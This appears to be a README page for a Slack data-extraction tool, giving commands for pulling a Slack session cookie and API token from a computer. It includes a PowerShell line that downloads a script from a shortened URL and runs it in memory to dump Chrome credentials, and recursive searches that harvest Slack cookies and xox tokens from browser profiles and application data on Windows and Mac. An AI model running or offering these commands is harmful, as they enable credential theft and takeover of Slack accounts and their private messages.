# Obtaining the Browser Session Cookie (dCookie)

## From Chrome on Windows Using Chrome Itself

You can download a [demo video here](https://github.com/clr2of8/SlackExtract/blob/master/imgs/dCookie.mp4?raw=true) showing how to manually extract the *dCookie* value from Chrome via the Chrome Settings menu. Other browsers provide functionality for viewing the cookies as well, but you'll have to google that one on your own.

## From Chrome on Windows using PowerShell

```powershell -ex b -c "IEX((new-object net.webclient).downloadstring('https://bit.ly/2OMBArT'));Get-ChromeCreds -SlackExtract"```

## From Firefox on Windows using PowerShell

```(dir -Recurse $env:APPDATA\Mozilla\Firefox\Profiles\ | select-string -ErrorAction Ignore -Pattern "(?<=slack.comd)(.*)(?=.slack.com)").matches.value```

# Obtaining the API Token (SlackToken)

## From Mac OS X

```grep --colour -Eoair "xox[a-z]-[0-9a-f-]+" ~/Library/Application\ Support 2> /dev/null```

## From Windows PowerShell

```(dir -Recurse $env:APPDATA\ | select-string -ErrorAction Ignore -Pattern "xox[a-z]-[0-9a-f-]+" ).matches.value```



